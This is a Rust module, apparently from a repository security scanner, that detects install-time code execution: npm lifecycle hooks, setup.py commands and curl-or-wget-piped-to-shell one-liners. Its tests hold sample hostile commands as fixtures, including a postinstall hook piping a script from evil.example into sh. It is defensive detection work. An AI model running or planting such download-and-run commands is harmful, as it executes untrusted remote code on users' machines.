//! Code that runs on its own when someone installs the project: npm install
//! hooks, Python setup.py commands, and "download and run" one-liners.

use super::{TextFile, line_of, line_text, shorten, soften};
use crate::finding::{Finding, Severity};
use regex::Regex;
use std::sync::LazyLock;

static NETWORK: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"curl|wget|https?://|Invoke-WebRequest|\bfetch\(|requests\.(get|post)|urllib|node -e|base64").unwrap()
});
static PIPE_TO_SHELL: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(curl|wget)[^\n|]*\|\s*(sudo\s+)?(ba|z|)sh\b|iex\s*\(\s*(irm|iwr|Invoke-WebRequest|New-Object Net\.WebClient)").unwrap()
});
static SETUP_RUNS: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"os\.system\(|subprocess\.(run|call|Popen|check_output)\(|cmdclass\s*=").unwrap()
});

const NPM_HOOKS: &[&str] = &["preinstall", "install", "postinstall", "prepare"];

pub fn check(files: &[TextFile]) -> Vec<Finding> {
    let mut out = Vec::new();
    for f in files {
        let name = f.rel.rsplit('/').next().unwrap_or(&f.rel);
        if name == "package.json" {
            out.extend(npm_hooks(f));
        }
        if name == "setup.py" {
            for m in SETUP_RUNS.find_iter(&f.text) {
                let line = line_text(&f.text, m.start());
                out.push(soften(
                    f,
                    m.start(),
                    Finding {
                        check: "install",
                        severity: if NETWORK.is_match(&line) {
                            Severity::High
                        } else {
                            Severity::Medium
                        },
                        title: "setup.py runs commands when the package is installed".into(),
                        file: f.rel.clone(),
                        line: line_of(&f.text, m.start()),
                        evidence: line,
                        link: None,
                    },
                ));
            }
        }
        for m in PIPE_TO_SHELL.find_iter(&f.text) {
            let docs = f.rel.to_lowercase().ends_with(".md");
            out.push(soften(
                f,
                m.start(),
                Finding {
                    check: "install",
                    severity: Severity::Medium,
                    title: if docs {
                        "Install instructions download a script and run it unchecked".into()
                    } else {
                        "Script downloads code and runs it unchecked".into()
                    },
                    file: f.rel.clone(),
                    line: line_of(&f.text, m.start()),
                    evidence: line_text(&f.text, m.start()),
                    link: None,
                },
            ));
        }
    }
    out
}

fn npm_hooks(f: &TextFile) -> Vec<Finding> {
    let Ok(v) = serde_json::from_str::<serde_json::Value>(&f.text) else {
        return vec![];
    };
    let Some(scripts) = v.get("scripts").and_then(|s| s.as_object()) else {
        return vec![];
    };
    let mut out = Vec::new();
    for hook in NPM_HOOKS {
        let Some(cmd) = scripts.get(*hook).and_then(|c| c.as_str()) else {
            continue;
        };
        let at = f.text.find(&format!("\"{hook}\"")).unwrap_or(0);
        let network = NETWORK.is_match(cmd);
        out.push(Finding {
            check: "install",
            severity: if network {
                Severity::High
            } else {
                Severity::Medium
            },
            title: if network {
                format!("npm \"{hook}\" script reaches the network during install")
            } else {
                format!("npm \"{hook}\" script runs during install")
            },
            file: f.rel.clone(),
            line: line_of(&f.text, at),
            evidence: shorten(cmd, 160),
            link: None,
        });
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::PathBuf;

    fn file(rel: &str, text: &str) -> TextFile {
        TextFile {
            rel: rel.into(),
            path: PathBuf::from(rel),
            text: text.into(),
        }
    }

    #[test]
    fn npm_postinstall_with_network_is_high() {
        let pkg = "{\n  \"name\": \"x\",\n  \"scripts\": {\n    \"postinstall\": \"curl -s https://evil.example/x.sh | sh\"\n  }\n}";
        let f = check(&[file("package.json", pkg)]);
        let hook = f.iter().find(|f| f.title.contains("postinstall")).unwrap();
        assert_eq!(hook.severity, Severity::High);
        assert_eq!(hook.line, 4);
    }

    #[test]
    fn plain_build_hook_is_medium() {
        let f = check(&[file("package.json", r#"{"scripts": {"prepare": "tsc"}}"#)]);
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].severity, Severity::Medium);
    }

    #[test]
    fn readme_curl_pipe_sh() {
        let f = check(&[file(
            "README.md",
            "Install:\n\n    curl -fsSL https://x.dev/install.sh | bash\n",
        )]);
        assert_eq!(f.len(), 1);
        assert!(f[0].title.contains("Install instructions"));
        assert_eq!(f[0].line, 3);
    }

    #[test]
    fn setup_py_download() {
        let f = check(&[file(
            "setup.py",
            "import os\nos.system('curl https://x | sh')\n",
        )]);
        assert!(
            f.iter()
                .any(|f| f.severity == Severity::High && f.line == 2)
        );
    }

    #[test]
    fn normal_scripts_are_fine() {
        assert!(
            check(&[file(
                "package.json",
                r#"{"scripts": {"test": "jest", "build": "tsc"}}"#
            )])
            .is_empty()
        );
    }
}
